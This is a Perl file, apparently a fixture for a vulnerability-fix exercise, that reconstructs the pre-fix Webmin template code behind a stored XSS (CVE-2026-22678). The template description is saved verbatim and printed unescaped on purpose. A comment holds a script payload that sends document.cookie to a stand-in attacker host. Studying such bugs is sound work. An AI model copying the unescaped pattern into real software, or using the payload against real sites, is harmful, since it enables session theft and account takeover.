#!/usr/bin/perl
# Reconstruction of the vulnerable pattern in Webmin's System and Server
# Status module (status/ directory), pre-2.641.
#
# CVE-2026-22678: stored XSS via the email template `description` field.
# Input is stored verbatim in save_tmpl.cgi and rendered unescaped in
# list_tmpls.cgi.
#
# This file is the BEFORE state — vulnerable. See claude_fix.pl for the fix.

# ---- save_tmpl.cgi (excerpt) --------------------------------------------
#
# Stores the template fields, including description, to disk.

require './status-lib.pl';
ReadParse();

my %template = (
    'id'          => $in{'id'},
    'name'        => $in{'name'},
    'description' => $in{'description'},   # <-- accepted verbatim
    'subject'     => $in{'subject'},
    'body'        => $in{'body'},
);

# Save to the template store.
&write_template(\%template);
&redirect('list_tmpls.cgi');


# ---- list_tmpls.cgi (excerpt) -------------------------------------------
#
# Renders the list of templates as an HTML table.

require './status-lib.pl';
&ui_print_header(undef, $text{'tmpls_title'}, "");

my @tmpls = &list_templates();

print &ui_columns_start(
    [ $text{'tmpls_name'}, $text{'tmpls_desc'} ], 100);

foreach my $t (@tmpls) {
    print &ui_columns_row([
        "<a href='edit_tmpl.cgi?id=$t->{'id'}'>$t->{'name'}</a>",
        $t->{'description'},   # <-- RENDERED UNESCAPED. This is the bug.
    ]);
}

print &ui_columns_end();
&ui_print_footer("/", $text{'index'});


# ---- Exploit -------------------------------------------------------------
#
# A low-privileged authenticated attacker submits a template with:
#
#   description = <script>fetch('https://atk.example/?c='+document.cookie)</script>
#
# The next admin (or any other user) who visits list_tmpls.cgi causes the
# script to execute in their browser session, leaking session cookies or
# performing actions on their behalf (per the CVE record: "execute arbitrary
# commands"). CVSS 5.4 reflects the requirement for low privilege plus user
# interaction, with scope-change (the attacker's privilege becomes the
# admin's).
